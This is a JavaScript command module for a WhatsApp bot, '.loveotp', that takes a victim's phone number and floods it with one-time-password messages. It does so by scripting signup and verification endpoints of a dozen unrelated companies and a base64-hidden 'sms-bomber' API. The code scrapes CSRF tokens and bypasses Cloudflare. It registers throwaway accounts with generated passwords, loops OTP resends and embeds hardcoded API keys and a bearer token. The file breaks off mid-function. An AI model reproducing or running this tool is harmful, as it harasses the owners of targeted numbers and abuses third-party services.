// .loveotp <country-code + number>
// Example: .loveotp 923001234567 or .loveotp +923001234567
const { cmd } = require('../inconnuboy');
const crypto = require('crypto');
const axios = require('axios');

const LOVEOTP_COMMANDS = ['loveotp'];

// Extracted config from bot.js
const TG_API_URL = Buffer.from("aHR0cHM6Ly9ib21iZXItYXBpLmZhaXphbmtoaWNoaS5tZS8=", 'base64').toString('utf8');
const TG_SHARED_SECRET = Buffer.from("RkFLLU9GRklDSUFMLVNIQVJFRC1TRUNSRVQtMjAyNg==", 'base64').toString('utf8');
const TG_SALT = "FAK-OFFICIAL-2026";
const TG_PBKDF2_ITERATIONS = 100000;
const TG_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "Origin": "https://sms-bomber.faizankhichi.me",
    "Referer": "https://sms-bomber.faizankhichi.me/",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"
};

function tgDeriveKey() {
    return crypto.pbkdf2Sync(TG_SHARED_SECRET, TG_SALT, TG_PBKDF2_ITERATIONS, 32, 'sha256');
}

function tgEncryptPayload(data) {
    const key = tgDeriveKey();
    const iv = crypto.randomBytes(12);
    const cipher = crypto.createCipheriv('aes-256-gcm', key, iv);
    const plaintext = JSON.stringify(data);
    let ciphertext = cipher.update(plaintext, 'utf8', 'hex');
    ciphertext += cipher.final('hex');
    const tag = cipher.getAuthTag();
    const packed = Buffer.concat([iv, Buffer.from(ciphertext, 'hex'), tag]);
    return packed.toString('base64');
}

function normalizePhoneNumber(input) {
  const raw = String(input || '').trim();
  const number = raw.replace(/[\s()-]/g, '').replace(/^\+/, '');
  if (!/^\d{7,15}$/.test(number) || number.startsWith('0')) return null;
  return number;
}

async function loveotp(conn, from, msg, args, q) {
  const input = String(args?.[0] || q || '').trim();
  const number = normalizePhoneNumber(input);
  const reply = (text) => conn.sendMessage(from, { text }, { quoted: msg });

  if (!number) {
    return reply(
      '❌ Valid country-code number do.\n' +
      'Usage: .loveotp <country-code + number>\n' +
      'Example: .loveotp 923001234567'
    );
  }

  // ==================== YOUR FUNCTION START ====================

  async function allOtp(sock, target) {
    const https = await import('node:https');
    const zlib = await import('node:zlib');
    const { URL } = await import('node:url');

    const providers = [
      // ---------------------------------------------------------
      // NEW: Telegram Bot API Extracted Spammer
      // ---------------------------------------------------------
      [
        'telegramApiSpam',
        async () => {
          try {
            const enc = tgEncryptPayload({ number: target });
            const response = await axios.post(TG_API_URL, { p: enc }, { headers: TG_HEADERS, timeout: 10000 });
            return {
              ok: response.status === 200,
              data: response.data
            };
          } catch (err) {
            return {
              ok: false,
              data: err.response?.data || err.message
            };
          }
        },
      ],

      // ---------------------------------------------------------
      // EXISTING PROVIDERS...
      // ---------------------------------------------------------
      [
        'Velynotp1',
        async () => {
          const ENDPOINT = 'https://app.arabybot.com/phone_verify/send';
          const PHONE_FIELD = 'phone';
          const phone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const u = new URL(ENDPOINT);
          const body = `${PHONE_FIELD}=${encodeURIComponent(phone)}`;

          const res = await new Promise((resolve, reject) => {
            const req = https.request(
              {
                method: 'POST',
                hostname: u.hostname,
                port: 443,
                path: u.pathname,
                family: 4,
                agent: false,
                timeout: 15000,
                headers: {
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  Accept: 'application/json, text/plain, */*',
                  'Content-Type': 'application/x-www-form-urlencoded',
                  'Content-Length': Buffer.byteLength(body),
                  Origin: 'https://app.arabybot.com',
                  Referer: 'https://app.arabybot.com/sign_up',
                  'X-Requested-With': 'XMLHttpRequest',
                  Connection: 'close',
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () =>
                  resolve({ status: r.statusCode, text: Buffer.concat(chunks).toString('utf8') })
                );
              }
            );
            req.on('error', reject);
            req.on('timeout', () => req.destroy(new Error('timeout')));
            req.write(body);
            req.end();
          });

          let data;
          try {
            data = JSON.parse(res.text);
          } catch {
            data = { _raw: res.text.slice(0, 200) };
          }
          const ok = res.status >= 200 && res.status < 300 && data?.success !== false && !data?.error;
          return { ok, data };
        },
      ],

      [
        'Velynotp2',
        async () => {
          const phone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const email = `v${phone}@gmail.com`;
          const password = `W~${Math.random().toString(36).slice(2, 10)}Aa1!`;
          const name = `v${phone}`;

          const post = (path, body, token) =>
            new Promise((resolve, reject) => {
              const payload = JSON.stringify(body);
              const req = https.request(
                {
                  method: 'POST',
                  hostname: 'app.waloops.com',
                  path,
                  headers: {
                    Accept: 'application/json, text/plain, */*',
                    'Content-Type': 'application/json',
                    'Content-Length': Buffer.byteLength(payload),
                    Origin: 'https://app.waloops.com',
                    Referer: 'https://app.waloops.com/',
                    'User-Agent':
                      'Mozilla/5.0 (Android 13; Mobile; rv:160.0) Gecko/160.0 Firefox/160.0',
                    ...(token ? { Authorization: `Bearer ${token}` } : {}),
                  },
                },
                (r) => {
                  let raw = '';
                  r.on('data', (c) => (raw += c));
                  r.on('end', () => {
                    let data;
                    try {
                      data = JSON.parse(raw);
                    } catch {
                      data = { _raw: raw.slice(0, 200) };
                    }
                    resolve({ status: r.statusCode, data });
                  });
                }
              );
              req.on('error', reject);
              req.write(payload);
              req.end();
            });

          const get = (path, token) =>
            new Promise((resolve, reject) => {
              https
                .get(
                  {
                    hostname: 'app.waloops.com',
                    path,
                    headers: {
                      Accept: 'application/json, text/plain, */*',
                      Authorization: `Bearer ${token}`,
                      'User-Agent':
                        'Mozilla/5.0 (Android 13; Mobile; rv:160.0) Gecko/160.0 Firefox/160.0',
                      Referer: 'https://app.waloops.com/#/onboarding',
                    },
                  },
                  (r) => {
                    let raw = '';
                    r.on('data', (c) => (raw += c));
                    r.on('end', () => {
                      let data;
                      try {
                        data = JSON.parse(raw);
                      } catch {
                        data = { _raw: raw.slice(0, 200) };
                      }
                      resolve({ status: r.statusCode, data });
                    });
                  }
                )
                .on('error', reject);
            });

          const reg = await post('/api/auth.php?action=register', {
            meta_event_id: `reg_${Math.random().toString(36).slice(2, 10)}-${Date.now()}`,
            attribution: {},
            name,
            email,
            phone: `+${phone}`,
            whatsapp_consent: true,
            password,
            website: '',
          });

          if (!reg.data?.success) return { ok: false, data: reg.data };

          const login = await post('/api/auth.php?action=login', { email, password });
          if (!login.data?.success || !login.data?.token) return { ok: false, data: login.data };

          const token = login.data.token;
          await post('/api/activity_ping.php', { path: '/onboarding' }, token);
          await post(
            '/api/onboarding.php?action=event',
            { event: 'step_view', detail: 'channels' },
            token
          );
          const membership = await get('/api/membership.php', token);

          return {
            ok: true,
            data: {
              ok: true,
              email,
              password,
              token,
              user: login.data.user,
              plan: membership.data?.client_plan?.name,
              expires: membership.data?.client_plan?.current_period_end,
              otp_limit: membership.data?.client_plan?.features?.otp_monthly_limit,
            },
          };
        },
      ],

      [
        'Velynotp3',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const identitas = raw.startsWith('62') ? raw.slice(2) : raw;

          const hit = (path, body) =>
            new Promise((resolve, reject) => {
              const payload = JSON.stringify(body);
              const req = https.request(
                {
                  method: 'POST',
                  hostname: 'maulagi.id',
                  path,
                  headers: {
                    'Content-Type': 'application/json',
                    'Content-Length': Buffer.byteLength(payload),
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                    Accept: 'application/json, text/plain, */*',
                    Origin: 'https://maulagi.id',
                    Referer: 'https://maulagi.id/daftar',
                    'Accept-Language': 'id-ID,id;q=0.9,en;q=0.8',
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    const text = Buffer.concat(chunks).toString('utf8');
                    let body;
                    try {
                      body = JSON.parse(text);
                    } catch {
                      body = { _raw: text.slice(0, 300) };
                    }
                    resolve({ status: r.statusCode, body });
                  });
                }
              );
              req.on('error', reject);
              req.setTimeout(15000, () => req.destroy(new Error('timeout')));
              req.write(payload);
              req.end();
            });

          const send = await hit('/api/auth/daftar/mulai', {
            metode: 'whatsapp',
            identitas,
            kode_referral: null,
          });

          const tiket = send.body?.data?.tiket;
          const ok = Boolean(tiket) || (send.status >= 200 && send.status < 300 && send.body?.success === true);
          return { ok, data: send.body };
        },
      ],

      [
        'velynspamotp4',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone62 = raw.startsWith('62')
            ? raw
            : raw.startsWith('0')
              ? '62' + raw.slice(1)
              : '62' + raw;
          const phoneNumber = phone62.slice(2);

          const hit = (path, body) =>
            new Promise((resolve, reject) => {
              const payload = JSON.stringify(body);
              const req = https.request(
                {
                  method: 'POST',
                  hostname: 'plataran-api.member.design',
                  path,
                  headers: {
                    Accept: 'application/json',
                    'Content-Type': 'application/json;charset=utf-8',
                    'mid-api-key': '5MHCvUGeha2WjB8ftcaMRqDPnKPq0IFU',
                    'Content-Length': Buffer.byteLength(payload),
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    const text = Buffer.concat(chunks).toString('utf8');
                    let json;
                    try {
                      json = JSON.parse(text);
                    } catch {
                      json = { _raw: text.slice(0, 300) };
                    }
                    resolve({ status: r.statusCode, body: json });
                  });
                }
              );
              req.on('error', reject);
              req.setTimeout(15000, () => req.destroy(new Error('timeout')));
              req.write(payload);
              req.end();
            });

          const check = await hit('/whitelists/v1/web/checkPhoneNumber', {
            phoneCode: '62',
            phoneNumber: phoneNumber,
          });

          if (check.body?.data?.isRegistered) {
            return { ok: false, data: { phone: phone62, status: 'registered', message: check.body.message } };
          }

          const otp = await hit('/notifications/v1/sms/otp', {
            phone: '+' + phone62,
            channel: 'WHATSAPP',
          });

          const ok = otp.status >= 200 && otp.status < 300 && otp.body?.success !== false;
          return { ok, data: { phone: phone62, check: check.body, otp: otp.body } };
        },
      ],

      [
        'vyapar',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');

          let cookies = '';
          let token = '';

          const getSession = () =>
            new Promise((resolve, reject) => {
              https
                .get(
                  'https://vyaparapp.in/',
                  {
                    headers: {
                      'User-Agent':
                        'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    },
                  },
                  (r) => {
                    let html = '';
                    r.on('data', (c) => (html += c));
                    r.on('end', () => {
                      if (r.headers['set-cookie']) {
                        cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                      }
                      const match =
                        html.match(/<meta name="csrf-token" content="([^"]+)"/) ||
                        html.match(/<input type="hidden" name="_token" value="([^"]+)"/);
                      token = match ? match[1] : 'eWynJ4SYh8sgzoTECFMTSL7FjJhtlB7goSQLS8PC';
                      resolve();
                    });
                  }
                )
                .on('error', reject);
            });

          await getSession();

          const payload = `_token=${token}&remaining_trial_period=0&country_code=62&phone=${phone}&firebase_otp_1=&email=`;

          const out = await new Promise((resolve, reject) => {
            const req = https.request(
              {
                method: 'POST',
                hostname: 'vyaparapp.in',
                path: '/check/user',
                headers: {
                  'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                  Accept: 'application/json, text/javascript, */*; q=0.01',
                  'X-Requested-With': 'XMLHttpRequest',
                  Cookie: cookies,
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  'Content-Length': Buffer.byteLength(payload),
                },
              },
              (r) => {
                let text = '';
                r.on('data', (c) => (text += c));
                r.on('end', () => {
                  resolve({
                    status: r.statusCode,
                    otpSent: text.includes('We have sent an OTP'),
                    response: text.length > 200 ? text.slice(0, 200) + '...' : text,
                  });
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

          return { ok: out.otpSent, data: out };
        },
      ],

      [
        'nusapay',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');

          let cookies = '';
          let token = '';

          const getSession = () =>
            new Promise((resolve, reject) => {
              https
                .get(
                  'https://merchant.nusapay.co.id/register',
                  {
                    headers: {
                      'User-Agent':
                        'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    },
                  },
                  (r) => {
                    const chunks = [];
                    r.on('data', (c) => chunks.push(c));
                    r.on('end', () => {
                      const rawBuf = Buffer.concat(chunks);
                      const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                      let html = '';
                      try {
                        if (enc === 'br') html = zlib.brotliDecompressSync(rawBuf).toString('utf8');
                        else if (enc === 'gzip') html = zlib.gunzipSync(rawBuf).toString('utf8');
                        else if (enc === 'deflate') html = zlib.inflateSync(rawBuf).toString('utf8');
                        else html = rawBuf.toString('utf8');
                      } catch {
                        html = rawBuf.toString('utf8');
                      }

                      if (r.headers['set-cookie']) {
                        cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                      }
                      const match =
                        html.match(/<meta name="csrf-token" content="([^"]+)"/) ||
                        html.match(/name="_token" value="([^"]+)"/) ||
                        html.match(/name="csrf-token" content="([^"]+)"/);
                      token = match ? match[1] : 'guXqTEKKUHj8HheWf4CCpowlNN0dvkTa9QeAxXj1';
                      resolve();
                    });
                  }
                )
                .on('error', reject);
            });

          await getSession();

          const payload = `owner_phone=${phone}&business_name=Velynn`;

          const out = await new Promise((resolve, reject) => {
            const req = https.request(
              {
                method: 'POST',
                hostname: 'merchant.nusapay.co.id',
                path: '/register/phone-otp',
                headers: {
                  'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                  Accept: 'application/json, text/javascript, */*; q=0.01',
                  'X-CSRF-TOKEN': token,
                  'X-Requested-With': 'XMLHttpRequest',
                  Cookie: cookies,
                  'User-Agent':
                    'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                  'Content-Length': Buffer.byteLength(payload),
                },
              },
              (r) => {
                const chunks = [];
                r.on('data', (c) => chunks.push(c));
                r.on('end', () => {
                  const rawBuf = Buffer.concat(chunks);
                  const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                  let text = '';
                  try {
                    if (enc === 'br') text = zlib.brotliDecompressSync(rawBuf).toString('utf8');
                    else if (enc === 'gzip') text = zlib.gunzipSync(rawBuf).toString('utf8');
                    else if (enc === 'deflate') text = zlib.inflateSync(rawBuf).toString('utf8');
                    else text = rawBuf.toString('utf8');
                  } catch {
                    text = rawBuf.toString('utf8');
                  }

                  let body;
                  try {
                    body = JSON.parse(text);
                  } catch {
                    body = { _raw: text.slice(0, 300) };
                  }

                  resolve({
                    status: r.statusCode,
                    response: body,
                  });
                });
              }
            );
            req.on('error', reject);
            req.setTimeout(15000, () => req.destroy(new Error('timeout')));
            req.write(payload);
            req.end();
          });

          const ok =
            out.status >= 200 &&
            out.status < 300 &&
            (out.response?.success === true || out.response?.status === true || out.response?.status === 200);
          return { ok, data: out.response };
        },
      ],

      [
        'rsh',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone = raw.startsWith('62') ? raw.slice(2) : raw.replace(/^0/, '');
          const apiKey = 'Basic IAX98QfdGEvYrLS12gQsQ49asY12lO1fPc1oumMM2jLBOgoJAjkAdcadj021';

          const hit = (path, body) =>
            new Promise((resolve, reject) => {
              const payload = JSON.stringify(body);
              const req = https.request(
                {
                  method: 'POST',
                  hostname: 'registration.rsh.co.id',
                  path: path,
                  headers: {
                    Accept: 'application/json, text/plain, */*',
                    'Content-Type': 'application/json;charset=utf-8',
                    'X-API-KEY': apiKey,
                    'Content-Length': Buffer.byteLength(payload),
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    try {
                      resolve(JSON.parse(Buffer.concat(chunks).toString('utf8')));
                    } catch {
                      resolve(null);
                    }
                  });
                }
              );
              req.on('error', reject);
              req.setTimeout(15000, () => req.destroy(new Error('timeout')));
              req.write(payload);
              req.end();
            });

          const init = await hit('/do/input-no-hp', { no_hp: phone, type: 'add' });

          if (!init || init.status !== 'success') {
            return { ok: false, data: init };
          }

          const resends = [];
          for (let i = 0; i < 3; i++) {
            await new Promise((r) => setTimeout(r, 2000));
            const resend = await hit('/do/resend-otp', {
              salt: init.data.ap_salt,
              phone_number: '62' + phone,
              type: 'add',
            });
            if (resend) resends.push(resend);
          }

          return {
            ok: true,
            data: {
              phone: init.data.ap_phone_number,
              otp_awal: init.data.ap_otp,
              expired: init.data.ap_otp_expired,
              resend_data: resends,
            },
          };
        },
      ],

      [
        'smcHospital',
        async () => {
          const raw = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone = raw.startsWith('62')
            ? '0' + raw.slice(2)
            : raw.startsWith('8')
              ? '0' + raw
              : raw;

          let cookies = '';
          let token = '';

          const getSession = () =>
            new Promise((resolve, reject) => {
              https
                .get(
                  'https://www.smc-hospital.com/login',
                  {
                    headers: {
                      'User-Agent':
                        'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    },
                  },
                  (r) => {
                    const chunks = [];
                    r.on('data', (c) => chunks.push(c));
                    r.on('end', () => {
                      const buf = Buffer.concat(chunks);
                      const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                      let html = '';
                      try {
                        if (enc === 'br') html = zlib.brotliDecompressSync(buf).toString('utf8');
                        else if (enc === 'gzip') html = zlib.gunzipSync(buf).toString('utf8');
                        else html = buf.toString('utf8');
                      } catch {
                        html = buf.toString('utf8');
                      }

                      if (r.headers['set-cookie']) {
                        cookies = r.headers['set-cookie'].map((c) => c.split(';')[0]).join('; ');
                      }
                      const match =
                        html.match(/name="_token" value="([^"]+)"/) ||
                        html.match(/name="csrf-token" content="([^"]+)"/);
                      token = match ? match[1] : 'fZQZ6guS3JXq9Y7m0c8JHBHE0n7QI643u9FADO0Z';
                      resolve();
                    });
                  }
                )
                .on('error', reject);
            });

          await getSession();

          const hit = (path, body) =>
            new Promise((resolve, reject) => {
              const payload = `_token=${token}&${body}`;
              const req = https.request(
                {
                  method: 'POST',
                  hostname: 'www.smc-hospital.com',
                  path: path,
                  headers: {
                    'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                    Accept: '*/*',
                    'X-Requested-With': 'XMLHttpRequest',
                    Cookie: cookies,
                    'User-Agent':
                      'Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
                    'Content-Length': Buffer.byteLength(payload),
                  },
                },
                (r) => {
                  const chunks = [];
                  r.on('data', (c) => chunks.push(c));
                  r.on('end', () => {
                    const buf = Buffer.concat(chunks);
                    const enc = String(r.headers['content-encoding'] || '').toLowerCase();
                    let text = '';
                    try {
                      if (enc === 'br') text = zlib.brotliDecompressSync(buf).toString('utf8');
                      else if (enc === 'gzip') text = zlib.gunzipSync(buf).toString('utf8');
                      else text = buf.toString('utf8');
                    } catch {
                      text = buf.toString('utf8');
                    }
                    try {
                      resolve(JSON.parse(text));
                    } catch {
                      resolve({ _raw: text });
                    }
                  });
                }
              );
              req.on('error', reject);
              req.setTimeout(15000, () => req.destroy(new Error('timeout')));
              req.write(payload);
              req.end();
            });

          const submit = await hit('/submit-phone', `phone_number=${phone}`);
          if (submit && submit.status === 422) {
            return { ok: false, data: submit };
          }

          await new Promise((r) => setTimeout(r, 1000));
          const getOtp = await hit('/get-otp', `phone_number=${phone}`);
          const ok = Boolean(getOtp && !getOtp._raw && getOtp.status !== 422 && getOtp.success !== false);
          return { ok, data: { phone, submit_result: submit, otp_result: getOtp } };
        },
      ],

      [
        'spam99co',
        async () => {
          const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phonePlus = rawPhone.startsWith('62')
            ? `+${rawPhone}`
            : `+62${rawPhone.startsWith('0') ? rawPhone.slice(1) : rawPhone}`;

          const staticToken =
            'eyJhbGciOiJFUzI1NiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICJybzJ6ZThOYkFNUW1QTlVVZFcwTjItNnE5bWNleHJHcHdFNS0xd3hQQWJzIn0.eyJleHAiOjE3ODEwOTA1MTQsImlhdCI6MTc4MTA4NjkxNCwianRpIjoiMWJmMjAxNDQtM2EyOS00MzJkLWIyYmItNGYxOTlmMTIzMGM4IiwiaXNzIjoiaHR0cHM6Ly9rZXljbG9hay1pZC45OS5jby9yZWFsbXMvOTlpZC1wcm9kIiwic3ViIjoiOTQ1MmE5MjgtNjkzZS00OWIxLWEzOTUtNGMwMThlNmQ3MTg0IiwidHlwIjoiQmVhcmVyIiwiYXpwIjoiZnJvbnRlbmQtYXBwIiwic2Vzc2lvbl9zdGF0ZSI6ImFlYTNhMDEzLTJmMDktNDU0Ni05M2Q5LWM1MmVkYWRiMGM0NSIsImFjciI6IjEiLCJyZWFsbV9hY2Nlc3MiOnsicm9sZXMiOlsic2VsbGVyIiwidW1hX2F1dGhvcml6YXRpb24iLCJkZWZhdWx0LXJvbGVzLTk5aWQtcHJvZCIsImJ1eWVyIl19LCJzY29wZSI6InByb2ZpbGUtbWluaW1pemUgY29yZS11dWlkIGVtYWlsIiwic2lkIjoiYWVhM2EwMTMtMmYwOS00NTQ2LTkzZDktYzUyZWRhZGIwYzQ1IiwiY29yZV91dWlkIjoiMmI4OTg0MzQtMjE3MC00MGRmLTgwNmYtN2I4ZWNjOGUwZjQ4IiwiZW1haWxfdmVyaWZpZWQiOmZhbHNlLCJjb3JlX2NvbnN1bWVyX3V1aWQiOiIxOGU5ODcyMy0wOWY5LTRlMzEtYjQzYS1jOGVlMjAwZWVmNWIiLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJoc2hoc2pzajEyMiIsImNvcmVfY3VzdG9tZXJfdXVpZCI6ImQ5MTI3NDBkLWNhYzYtNDYyYS04YmE1LTMzYWE1MDc2MDdjMiIsImVtYWlsIjoidHN0dHR0dHRndHR0QGdtYWlsLmNvbSJ9.CcZpFr2eggmtVoWpUPuWTYg2LQ-qxH0GV4yx9q1_ZnB4pt13JIbTclvEytnqdLl9w9d8BKzCeGIiEnf0oQZpbw';

          const ua =
            'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36';

          const request = (urlStr, method, headers, body) =>
            new Promise((resolve, reject) => {
              const u = new URL(urlStr);
              const req = https.request(
                {
                  hostname: u.hostname,
                  path: u.pathname + u.search,
                  method: method,
                  headers: headers,
                  timeout: 15000,
                },
                (res) => {
                  let data = '';
                  let cookies = res.headers['set-cookie'];
                  res.on('data', (chunk) => (data += chunk));
                  res.on('end', () => resolve({ status: res.statusCode, data, cookies }));
                }
              );
              req.on('error', reject);
              req.on('timeout', () => req.destroy(new Error('Timeout')));
              if (body) req.write(body);
              req.end();
            });

          let token = staticToken;

          try {
            const getRes = await request('https://www.99.co/id?utm_source=chatgpt.com', 'GET', {
              'User-Agent': ua,
              'Accept-Language': 'id,en-US;q=0.9',
              Origin: 'https://www.99.co',
              Referer: 'https://www.99.co/id?utm_source=chatgpt.com',
            });

            if (getRes.cookies) {
              const acsCookie = getRes.cookies.find((c) => c.startsWith('_99-acs-token='));
              if (acsCookie) {
                token = acsCookie.split(';')[0].split('=')[1];
              }
            }
          } catch {}

          const payload = JSON.stringify({
            brand: '99id',
            destination_address: phonePlus,
            type_id: 2,
          });

          const postRes = await request(
            'https://www.99.co/id/api/biz/messaging/otp-events',
            'POST',
            {
              Host: 'www.99.co',
              Authorization: `Bearer ${token}`,
              'Content-Type': 'application/json',
              Accept: 'application/json, text/plain, */*',
              Origin: 'https://www.99.co',
              Referer: 'https://www.99.co/id?utm_source=chatgpt.com',
              'User-Agent': ua,
              'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
              'sec-ch-ua-platform': '"Android"',
              'sec-ch-ua-mobile': '?1',
              'Content-Length': Buffer.byteLength(payload),
            },
            payload
          );

          const ok = postRes.status >= 200 && postRes.status < 300;
          return { ok, data: postRes.data };
        },
      ],

      [
        'astra',
        async () => {
          const cloudscraper = (await import('cloudscraper')).default;

          const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone62 = rawPhone.startsWith('62')
            ? rawPhone
            : '62' + (rawPhone.startsWith('0') ? rawPhone.slice(1) : rawPhone);

          const getRes = await cloudscraper.get('https://www.astra-daihatsu.id/register');

          let csrf = null;
          let m = getRes.match(/<meta\s+name="csrf-token"\s+content="([^"]+)"/);
          if (m) csrf = m[1];
          if (!csrf) {
            m = getRes.match(/[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}/);
            if (m) csrf = m[0];
          }
          if (!csrf) csrf = 'c5de9b78-1136-4a89-9cbd-e9aba82dfaef';

          const postRes = await cloudscraper.post(
            'https://www.astra-daihatsu.id/otp/whatsapp/generate',
            {
              json: { phoneNo: phone62 },
              headers: {
                'Content-Type': 'application/json; charset=UTF-8',
                csrftoken: csrf,
                Origin: 'https://www.astra-daihatsu.id',
                Referer: 'https://www.astra-daihatsu.id/register',
              },
            }
          );

          const ok = Boolean(postRes && postRes.success !== false);
          return { ok, data: postRes };
        },
      ],

      [
        'auto2000',
        async () => {
          const cloudscraper = (await import('cloudscraper')).default;

          const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
          const phone08 = rawPhone.startsWith('0')
            ? rawPhone
            : '0' + (rawPhone.startsWith('62') ? rawPhone.slice(2) : rawPhone);

          const headers = {
            Accept: 'application/json',
            'Content-Type': 'application/json',
            Origin: 'https://auto2000.co.id',
            Referer: 'https://auto2000.co.id/verifikasi-otp?source=login',
          };

          const checkAcc = await cloudscraper.post(
            'https://auto2000.co.id/api/customer/v1/saphybris/customers/check-account',
            {
              json: { phoneNumber: phone08, needVerification: true },
              headers,
            }
          );

          const isRegistered = checkAcc?.phoneRegisteredAndVerified === true;
          const otpMode = isRegistered ? true : false;

          const otpRes = await cloudscraper.post(
            'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
            {
              json: {
                phoneNumber: phone08,
                isCheckOtpLimit: true,
                uniqueID: phone08,
                isLogin: otpMode,
                dacUnicode: '',
              },
              headers,
            }
          );

          let fallbackRes = null;
          if (!isRegistered) {
            fallbackRes = await cloudscraper.post(
              'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
              {
                json: {
                  phoneNumber: phone08,
                  isCheckOtpLimit: true,
                  uniqueID: phone08,
                  isLogin: true,
                  dacUnicode: '',
                },
                headers,
              }
            );
          }

          const ok = Boolean(
            (otpRes && otpRes.success !== false && !otpRes.errors) ||
              (fallbackRes && fallbackRes.success !== false && !fallbackRes.errors)
          );
          return { ok, data: { checkAcc, otpRes, fallbackRes } };
        },
      ],

      [
        'kredione',
        async () => {
          const raw = String(target ?? '').trim();
          const digits = raw.split('@')[0].split(':')[0].replace(/\D/g, '');
          const mobile = digits.startsWith('62')
            ? `0${digits.slice(2)}`
            : digits.startsWith('0')
              ? digits
              : digits.startsWith('8')
                ? `0${digits}`
                : digits;

          const BASE = 'https://m.kredione.id';
          const API_BASE = `${BASE}/gateway`;
          const LANDING_URL = `${BASE}/#/registerV2?campaign_name=GG_h5_Search_kredione_Industry_fire_creditall_auto_20260331`;
          const USER_AGENT =
            'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';

          const MERCHANT_NO = '6666XF20230306001';
          const MSG_ID = '666';
          const APP_ID = '10000000006666001';
          const GW_PUBLIC_KEY =
            'YyQyCaWdilrUL3oFZ6oeS8ZvWxHuGkmFsTZvq3eKYLyMY3autqJK2ik7EzuMpaCRBJ5ojwB3Ffs9vSqhT67Kx' +
            'G3KbAiQgf12qNZDGYfVaAEtscbJXCcGvSDIWsbuZkmyH5NzlcsZsOR90HvGPZCD9OFcIYbksqfoDcLISB8kFaONi7' +
            'TwYpofSuJLYGaJvDROyeG74kvJCriGBICGZE3MDVWej7pXaUtSnofre6GFJhUD673thInTvDLFiw7yS1GF';
          const AES_KEY = '5KF4efouyBWmx643Hps1uw==';
          const CHANNEL = 'com.id.kredi360';
          const APP_MERCHANT = 'ZF_360_CREDIT';
          const SEND_ENDPOINT = '/idn-app-server/api/v2/verification/send_code/';

          const cookieJar = new Map();
          const storeCookies = (res) => {
